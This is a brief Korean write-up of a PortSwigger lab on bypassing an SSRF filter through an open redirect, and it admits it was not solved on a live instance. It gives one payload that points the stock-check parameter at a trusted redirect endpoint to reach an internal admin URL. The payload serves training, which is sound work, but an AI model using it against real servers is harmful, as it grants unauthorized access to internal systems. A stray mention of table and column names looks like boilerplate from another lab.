# 오픈 리다이렉션 취약점으로 필터를 우회하는 SSRF

- 원문: [Lab](https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

화이트리스트가 아닌 블랙리스트 우회를, 오픈 리다이렉트를 경유해 달성.

## 풀이

허용된 스톡 URL이 받는 path 파라미터가 오픈 리다이렉트면, 그걸로 내부로 점프.

```
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin
```

## 포인트

- 신뢰된 엔드포인트의 리다이렉트를 디딤돌로 사용.
